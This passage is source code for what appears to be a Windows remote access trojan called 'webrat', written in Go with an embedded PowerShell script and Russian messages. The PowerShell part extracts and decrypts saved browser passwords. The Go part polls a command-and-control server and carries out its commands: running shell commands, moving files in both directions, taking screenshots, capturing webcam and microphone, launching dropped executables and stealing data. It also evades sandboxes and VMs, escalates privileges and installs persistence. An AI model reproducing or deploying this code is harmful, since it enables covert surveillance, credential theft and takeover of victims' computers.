    [array]::Copy($ct, $blocks * 16, $b, 0, $rest)
    for ($j = 0; $j -lt 16; $j++) { $y[$j] = $y[$j] -bxor $b[$j] }
    $y = Mul $y $h
  }
  $lb = New-Object byte[] 16
  [array]::Copy([BitConverter]::GetBytes([uint64]($ct.Length * 8)), 0, $lb, 8, 8)
  for ($j = 0; $j -lt 16; $j++) { $y[$j] = $y[$j] -bxor $lb[$j] }
  $y = Mul $y $h

  $j0 = New-Object byte[] 16
  [array]::Copy($nonce, 0, $j0, 0, 12)
  $j0[15] = 1
  $enc = $aes.CreateEncryptor()
  $t = $enc.TransformFinalBlock($j0, 0, 16)
  $calc = New-Object byte[] 16
  for ($j = 0; $j -lt 16; $j++) { $calc[$j] = $t[$j] -bxor $y[$j] }
  for ($j = 0; $j -lt 16; $j++) { if ($calc[$j] -ne $tag[$j]) { throw 'tag' } }

  $dec = New-Object byte[] $ct.Length
  $ctr = [byte[]]$j0.Clone()
  for ($off = 0; $off -lt $ct.Length; $off += 16) {
    for ($k = 15; $k -ge 12; $k--) { $ctr[$k] = ($ctr[$k] + 1) -band 0xFF; if ($ctr[$k] -ne 0) { break } }
    $ks = $aes.CreateEncryptor().TransformFinalBlock($ctr, 0, 16)
    $n = [math]::Min(16, $ct.Length - $off)
    for ($j = 0; $j -lt $n; $j++) { $dec[$off + $j] = $ct[$off + $j] -bxor $ks[$j] }
  }
  return $dec
}

function Get-Key([string]$ls) {
  if (-not (Test-Path $ls)) { return $null }
  try {
    $j = Get-Content $ls -Raw | ConvertFrom-Json
    $b = [Convert]::FromBase64String($j.os_crypt.encrypted_key)
    $k = New-Object byte[] ($b.Length - 5)
    [array]::Copy($b, 5, $k, 0, $b.Length - 5)
    return [System.Security.Cryptography.ProtectedData]::Unprotect($k, $null, 'CurrentUser')
  } catch { return $null }
}

function Dec([byte[]]$blob, [byte[]]$key) {
  if ($blob.Length -lt 20) { return '' }
  $pre = [Text.Encoding]::ASCII.GetString($blob, 0, 3)
  if ($pre -eq 'v20') { return '<v20 app-bound>' }
  if ($pre -ne 'v10') {
    try { return [Text.Encoding]::UTF8.GetString([System.Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'CurrentUser')) } catch { return '' }
  }
  if (-not $key) { return '<нет ключа>' }
  $nonce = New-Object byte[] 12
  [array]::Copy($blob, 3, $nonce, 0, 12)
  $clen = $blob.Length - 31
  if ($clen -le 0) { return '' }
  $ct = New-Object byte[] $clen
  [array]::Copy($blob, 15, $ct, 0, $clen)
  $tag = New-Object byte[] 16
  [array]::Copy($blob, $blob.Length - 16, $tag, 0, 16)
  try { return [Text.Encoding]::UTF8.GetString((GcmDec $key $nonce $ct $tag)) } catch { return '<не расшифровано>' }
}

$lines = New-Object System.Collections.ArrayList
[void]$lines.Add('url | логин | пароль')

Get-ChildItem -Path (Join-Path $root 'browsers') -Recurse -Filter 'Login Data' | ForEach-Object {
  $file = $_.FullName
  $bname = $_.Directory.Parent.Name
  $key = Get-Key (Join-Path $_.Directory.Parent.FullName 'Local State')
  $db = [IntPtr]::Zero
  if ([WSQL]::Open($file, [ref]$db) -ne 0) { return }
  $st = [IntPtr]::Zero
  $tail = [IntPtr]::Zero
  if ([WSQL]::Prep($db, 'select origin_url, username_value, password_value from logins', -1, [ref]$st, [ref]$tail) -ne 0) {
    [void][WSQL]::Close($db)
    return
  }
  while ([WSQL]::Step($st) -eq 100) {
    $u = [Runtime.InteropServices.Marshal]::PtrToStringUni([WSQL]::Text($st, 0))
    $n = [Runtime.InteropServices.Marshal]::PtrToStringUni([WSQL]::Text($st, 1))
    $p = ''
    $len = [WSQL]::Bytes($st, 2)
    if ($len -gt 0) {
      $ptr = [WSQL]::Blob($st, 2)
      $blob = New-Object byte[] $len
      [Runtime.InteropServices.Marshal]::Copy($ptr, $blob, 0, $len)
      $p = Dec $blob $key
    }
    if ($u -or $n) { [void]$lines.Add("$bname | $u | $n | $p") }
  }
  [void][WSQL]::Fin($st)
  [void][WSQL]::Close($db)
}

$lines | Out-File -Encoding utf8 (Join-Path $root 'passwords.txt')
`

// ---- команды ----

func listDir(dir string) string {
	if dir == "" {
		dir = os.Getenv("USERPROFILE")
	}
	entries, err := os.ReadDir(dir)
	if err != nil {
		return "ошибка: " + err.Error()
	}
	type item struct {
		Name  string `json:"name"`
		Dir   bool   `json:"dir"`
		Size  int64  `json:"size"`
		Mtime int64  `json:"mtime"`
	}
	list := make([]item, 0, len(entries))
	for _, e := range entries {
		it := item{Name: e.Name(), Dir: e.IsDir()}
		if info, err := e.Info(); err == nil {
			it.Size = info.Size()
			it.Mtime = info.ModTime().UnixMilli()
		}
		list = append(list, it)
	}
	return jsonStr(list)
}

func zipDir(dir string) (string, error) {
	if dir == "" {
		return "", fmt.Errorf("нет пути")
	}
	out := filepath.Join(os.TempDir(), fmt.Sprintf("wr_%d.zip", time.Now().UnixNano()))
	ps := fmt.Sprintf(`Compress-Archive -LiteralPath '%s' -DestinationPath '%s' -Force`,
		strings.ReplaceAll(dir, "'", "''"), strings.ReplaceAll(out, "'", "''"))
	if err := hiddenCmd("powershell", "-NoProfile", "-Command", ps).Run(); err != nil {
		return "", err
	}
	st, err := os.Stat(out)
	if err != nil {
		return "", err
	}
	return jsonStr(map[string]any{"path": out, "size": st.Size()}), nil
}

func procList() string {
	out, err := hiddenCmd("tasklist", "/fo", "csv", "/nh").Output()
	if err != nil {
		return "ошибка: " + err.Error()
	}
	paths := map[string]string{}
	if pb, err := hiddenCmd("powershell", "-NoProfile", "-Command", `Get-Process|%{ "$($_.Id)|$($_.Path)" }`).Output(); err == nil {
		for _, line := range strings.Split(string(pb), "\n") {
			line = strings.TrimSpace(line)
			i := strings.Index(line, "|")
			if i <= 0 {
				continue
			}
			paths[line[:i]] = strings.TrimSpace(line[i+1:])
		}
	}
	self := os.Getpid()
	list := []map[string]any{}
	for _, line := range strings.Split(string(out), "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		parts := splitCSV(line)
		if len(parts) < 2 {
			continue
		}
		pid, err := strconv.Atoi(parts[1])
		if err != nil {
			continue
		}
		list = append(list, map[string]any{
			"pid": pid, "name": parts[0], "path": paths[parts[1]], "own": pid == self,
		})
	}
	return jsonStr(list)
}

func splitCSV(s string) []string {
	var out []string
	var cur strings.Builder
	inq := false
	for _, r := range s {
		switch {
		case r == '"':
			inq = !inq
		case r == ',' && !inq:
			out = append(out, cur.String())
			cur.Reset()
		default:
			cur.WriteRune(r)
		}
	}
	out = append(out, cur.String())
	return out
}

var msgButtons = map[string]uintptr{"ok": 0, "okcancel": 1, "yesno": 4, "yesnocancel": 3, "retrycancel": 5}
var msgIcons = map[string]uintptr{"error": 0x10, "warn": 0x30, "info": 0x40, "question": 0x20}
var msgNames = map[uintptr]string{1: "ok", 2: "cancel", 6: "да", 7: "нет", 4: "повтор", 5: "отмена"}

func showMsg(raw string) string {
	var m struct {
		Text    string `json:"text"`
		Title   string `json:"title"`
		Buttons string `json:"buttons"`
		Icon    string `json:"icon"`
	}
	json.Unmarshal([]byte(raw), &m)
	flags := msgButtons[m.Buttons] | msgIcons[m.Icon] | 0x4000 | 0x40000
	t, _ := syscall.UTF16PtrFromString(m.Text)
	c, _ := syscall.UTF16PtrFromString(m.Title)
	r, _, _ := procMessageBoxW.Call(0, uintptr(unsafe.Pointer(t)), uintptr(unsafe.Pointer(c)), flags)
	if name, ok := msgNames[r]; ok {
		return name
	}
	return "закрыто"
}

func toggleIcons() string {
	p, _ := syscall.UTF16PtrFromString("Progman")
	prog, _, _ := procFindWindowW.Call(uintptr(unsafe.Pointer(p)), 0)
	if prog == 0 {
		return "рабочий стол не найден"
	}
	d, _ := syscall.UTF16PtrFromString("SHELLDLL_DefView")
	def, _, _ := procFindWindowExW.Call(prog, 0, uintptr(unsafe.Pointer(d)), 0)
	if def == 0 {
		return "вид рабочего стола не найден"
	}
	l, _ := syscall.UTF16PtrFromString("SysListView32")
	lv, _, _ := procFindWindowExW.Call(def, 0, uintptr(unsafe.Pointer(l)), 0)
	if lv == 0 {
		return "список иконок не найден"
	}
	if isWindowVisible(lv) {
		procShowWindow.Call(lv, 0)
		return "иконки скрыты"
	}
	procShowWindow.Call(lv, 5)
	return "иконки показаны"
}

func isWindowVisible(h uintptr) bool {
	r, _, _ := procIsWindowVisible.Call(h)
	return r != 0
}

func volume(dir, count string) string {
	n, _ := strconv.Atoi(count)
	if n <= 0 || n > 60 {
		n = 5
	}
	var code uintptr
	switch dir {
	case "up":
		code = 0xAF
	case "down":
		code = 0xAE
	case "mute":
		code = 0xAD
		n = 1
	default:
		return "неизвестное действие"
	}
	for i := 0; i < n; i++ {
		procKeybdEvent.Call(code, 0, 0, 0)
		procKeybdEvent.Call(code, 0, 2, 0)
		time.Sleep(30 * time.Millisecond)
	}
	return "готово"
}

func setWall(file string) string {
	p, err := syscall.UTF16PtrFromString(file)
	if err != nil {
		return "плохой путь"
	}
	r, _, _ := procSystemParametersInfo.Call(20, 0, uintptr(unsafe.Pointer(p)), 0x01|0x02)
	if r == 0 {
		return "не удалось"
	}
	return "обои поставлены"
}

func openURL(u string) string {
	u = strings.TrimSpace(u)
	if u == "" {
		return "нет ссылки"
	}
	if !strings.Contains(u, "://") {
		u = "https://" + u
	}
	cc := hiddenCmd("rundll32", "url.dll,FileProtocolHandler", u)
	if err := cc.Start(); err != nil {
		return err.Error()
	}
	return "открыто"
}

func setClip(text string) string {
	if strings.TrimSpace(text) == "" {
		return "пустой текст"
	}
	ps := "Set-Clipboard -Value '" + strings.ReplaceAll(text, "'", "''") + "'"
	if err := hiddenCmd("powershell", "-NoProfile", "-Command", ps).Run(); err != nil {
		return err.Error()
	}
	return "скопировано"
}

func execFile(name, b64 string) string {
	name = strings.Map(func(r rune) rune {
		if strings.ContainsRune(`\/:*?"<>|`, r) {
			return '_'
		}
		return r
	}, filepath.Base(name))
	if name == "" || name == "." {
		name = "file.exe"
	}
	buf, err := base64.StdEncoding.DecodeString(b64)
	if err != nil {
		return "битый файл"
	}
	dir := filepath.Join(os.TempDir(), "webrat", "run")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return err.Error()
	}
	p := filepath.Join(dir, name)
	if err := os.WriteFile(p, buf, 0o755); err != nil {
		return err.Error()
	}
	if st, err := os.Stat(p); err != nil || st.Size() != int64(len(buf)) {
		return "файл записан не полностью"
	}

	ext := strings.ToLower(filepath.Ext(p))
	var cc *exec.Cmd
	how := "ассоциацией"
	switch ext {
	case ".exe", ".com", ".scr", ".pif":
		how = "напрямую"
		cc = exec.Command("cmd", "/c", "start", "", p)
	case ".bat", ".cmd":
		how = "через cmd"
		cc = exec.Command("cmd", "/c", "start", "", p)
	case ".ps1":
		how = "через powershell"
		cc = exec.Command("powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", p)
	case ".vbs", ".vbe", ".js", ".jse", ".wsf":
		how = "через wscript"
		cc = exec.Command("wscript", p)
	case ".msi":
		how = "через msiexec"
		cc = exec.Command("msiexec", "/i", p)
	default:
		cc = exec.Command("cmd", "/c", "start", "", p)
	}

	cc.Dir = dir
	cc.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	if err := cc.Start(); err != nil {
		// start не сработал — пробуем ShellExecute
		alt := exec.Command("rundll32", "url.dll,FileProtocolHandler", p)
		alt.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
		if err2 := alt.Start(); err2 != nil {
			return fmt.Sprintf("%s: %s / %s", how, err.Error(), err2.Error())
		}
		return "запущено через ShellExecute: " + name
	}
	return "запущено: " + name + " (" + how + ")"
}

func handleInput(raw string) string {
	var ev inputEvt
	if err := json.Unmarshal([]byte(raw), &ev); err != nil {
		return "битое событие"
	}
	w, h := screen()
	x := int(ev.X * float64(w))
	y := int(ev.Y * float64(h))
	switch ev.Type {
	case "move":
		moveTo(x, y)
	case "click":
		clickAt(x, y, false)
	case "rclick":
		clickAt(x, y, true)
	case "down":
		pressAt(x, y, true)
	case "up":
		pressAt(x, y, false)
	case "key":
		keyPress(ev.Key)
	case "text":
		typeText(ev.Text)
	default:
		return "неизвестное событие"
	}
	return "ok"
}

func handle(c cmd) {
	data := ""
	ok := true

	switch c.Type {
	case "shell":
		data = run(c.Arg)
	case "ls":
		data = listDir(c.Arg)
	case "zip":
		z, err := zipDir(c.Arg)
		if err != nil {
			ok, data = false, err.Error()
		} else {
			data = z
		}
	case "dl":
		off, ln := 0, 512*1024
		if i := strings.Index(c.Data, ":"); i > 0 {
			off, _ = strconv.Atoi(c.Data[:i])
			ln, _ = strconv.Atoi(c.Data[i+1:])
		}
		if ln <= 0 {
			ln = 512 * 1024
		}
		f, err := os.Open(c.Arg)
		if err != nil {
			ok, data = false, err.Error()
			break
		}
		st, err := f.Stat()
		if err != nil {
			f.Close()
			ok, data = false, err.Error()
			break
		}
		if _, err := f.Seek(int64(off), 0); err != nil {
			f.Close()
			ok, data = false, err.Error()
			break
		}
		buf := make([]byte, ln)
		n, _ := io.ReadFull(f, buf)
		f.Close()
		data = jsonStr(map[string]any{
			"size": st.Size(),
			"data": base64.StdEncoding.EncodeToString(buf[:n]),
		})
	case "up":
		buf, err := base64.StdEncoding.DecodeString(c.Data)
		if err != nil {
			ok, data = false, "битые данные"
			break
		}
		if err := os.MkdirAll(filepath.Dir(c.Arg), 0o755); err != nil {
			ok, data = false, err.Error()
			break
		}
		if err := os.WriteFile(c.Arg, buf, 0o644); err != nil {
			ok, data = false, err.Error()
			break
		}
		data = fmt.Sprintf("записано %d б", len(buf))
	case "shot":
		buf, err := grab(1)
		if err != nil {
			ok, data = false, err.Error()
		} else {
			data = base64.StdEncoding.EncodeToString(buf)
		}
	case "ps":
		data = procList()
	case "kill":
		if err := hiddenCmd("taskkill", "/f", "/pid", c.Arg).Run(); err != nil {
			ok, data = false, err.Error()
		} else {
			data = "закрыто"
		}
	case "devices":
		data = devices()
	case "cam":
		if strings.HasPrefix(c.Data, "start") {
			name := strings.TrimPrefix(c.Data, "start|")
			if err := camStart(name); err != nil {
				ok, data = false, err.Error()
			} else {
				data = "камера включена"
			}
		} else {
			camStop()
			data = "камера выключена"
		}
	case "mic":
		if strings.HasPrefix(c.Data, "start") {
			name := strings.TrimPrefix(c.Data, "start|")
			if err := micStart(name); err != nil {
				ok, data = false, err.Error()
			} else {
				data = "микрофон включён"
			}
		} else {
			micStop()
			data = "микрофон выключен"
		}
	case "steal":
		go stealRun()
		data = "сбор начат"
	case "exec":
		data = execFile(c.Arg, c.Data)
	case "wall":
		buf, err := base64.StdEncoding.DecodeString(c.Data)
		if err != nil {
			ok, data = false, "битая картинка"
			break
		}
		dir := filepath.Join(os.TempDir(), "webrat")
		os.MkdirAll(dir, 0o755)
		p := filepath.Join(dir, filepath.Base(c.Arg))
		if err := os.WriteFile(p, buf, 0o644); err != nil {
			ok, data = false, err.Error()
			break
		}
		data = setWall(p)
	case "url":
		data = openURL(c.Arg)
	case "msg":
		data = showMsg(c.Arg)
	case "volume":
		data = volume(c.Arg, c.Data)
	case "monitor":
		procSendMessageW.Call(0xFFFF, 0x0112, 0xF170, 2)
		data = "монитор выключен"
	case "swap":
		cur, _, _ := procGetSystemMetrics.Call(23)
		if cur != 0 {
			procSystemParametersInfo.Call(0x21, 0, 0, 0)
			data = "кнопки как обычно"
		} else {
			procSystemParametersInfo.Call(0x21, 1, 0, 0)
			data = "кнопки мыши поменяны"
		}
	case "icons":
		data = toggleIcons()
	case "clip":
		data = setClip(c.Arg)
	case "touch":
		os.MkdirAll(filepath.Dir(c.Arg), 0o755)
		f, err := os.OpenFile(c.Arg, os.O_CREATE|os.O_WRONLY, 0o644)
		if err != nil {
			ok, data = false, err.Error()
		} else {
			f.Close()
			data = "создано"
		}
	case "mkdir":
		if err := os.MkdirAll(c.Arg, 0o755); err != nil {
			ok, data = false, err.Error()
		} else {
			data = "создано"
		}
	case "mv":
		if err := os.Rename(c.Arg, c.Data); err != nil {
			ok, data = false, err.Error()
		} else {
			data = "переименовано"
		}
	case "rm":
		if err := os.RemoveAll(c.Arg); err != nil {
			ok, data = false, err.Error()
		} else {
			data = "удалено"
		}
	case "input":
		data = handleInput(c.Arg)
		if data != "ok" {
			ok = false
		}
	case "uninstall":
		post("/api/agent/result", map[string]any{"id": getID(), "cid": c.Cid, "ok": true, "data": "удалено"})
		uninstall()
		return
	default:
		ok, data = false, "неизвестная команда"
	}

	post("/api/agent/result", map[string]any{
		"id": getID(), "cid": c.Cid, "ok": ok, "data": data,
	})
}

// ---- main ----

func main() {
	elevated := false
	skipVM := false
	for _, a := range os.Args[1:] {
		switch a {
		case "-elev":
			elevated = true
		case "-novm":
			skipVM = true
		}
	}

	netLog("старт, c2=" + c2 + ", build=" + build)

	if vm == "1" && !skipVM && vmHit() {
		return
	}

	if admin == "1" && !isAdmin() {
		if !elevated && relaunchElevated() {
			time.Sleep(500 * time.Millisecond)
			return
		}
		msgBox("webrat", "клиент запущен без прав администратора.\n\nЗапустите файл с правами администратора: правый клик по exe → «Запуск от имени администратора».")
		return
	}
	if elevated {
		time.Sleep(1200 * time.Millisecond)
	}

	if selfCopy() {
		time.Sleep(400 * time.Millisecond)
		return
	}
	if !acquireLock(6 * time.Second) {
		time.Sleep(300 * time.Millisecond)
		return
	}

	procSetProcessDPIAware.Call()
	install()
	go guardLoop()
	ffmpegStart()
	setID(machineID())
	go captureLoop()
	go thumbLoop()

	host, _ := os.Hostname()
	osName := "windows " + os.Getenv("PROCESSOR_ARCHITECTURE")
	upSec, procN, appN, sandbox := sandboxFacts()
	vtFlag := "0"
	if sandbox {
		vtFlag = "1"
		netLog(fmt.Sprintf("похоже на песочницу: процессов %d, программ %d, уведомления выключены", procN, appN))
	}

	for {
		res, body, err := post("/api/agent/register", map[string]any{
			"id": getID(), "host": host, "os": osName,
			"user": os.Getenv("USERNAME"), "owner": owner, "tag": tag, "build": build,
			"up": upSec, "procs": procN, "apps": appN, "vt": vtFlag,
		})
		if err != nil || res.StatusCode != 200 {
			if err == nil && res.StatusCode == 401 {
				time.Sleep(15 * time.Second)
			} else {
				time.Sleep(5 * time.Second)
			}
			continue
		}
		var reg struct {
			ID string `json:"id"`
			IP string `json:"ip"`
		}
		json.Unmarshal(body, &reg)
		if reg.ID != "" {
			setID(reg.ID)
		}
		if !sandbox {
			go announce(reg.IP)
		}
		if autosteal == "1" && !sandbox {
			autosteal = "0"
			go stealRun()
		}

		for {
			res, body, err := post("/api/agent/poll", map[string]any{"id": getID(), "tag": tag})
			if err != nil {
				streamOn.Store(false)
				time.Sleep(3 * time.Second)
				continue
			}
			if res.StatusCode != 200 {
				streamOn.Store(false)
				time.Sleep(2 * time.Second)
				break
			}
			var pr struct {
				Commands []cmd `json:"commands"`
				Stream   bool  `json:"stream"`
			}
			json.Unmarshal(body, &pr)
			streamOn.Store(pr.Stream)
			for _, c := range pr.Commands {
				go handle(c)
			}
			time.Sleep(pollEvery)
		}
		camStop()
		micStop()
	}
}
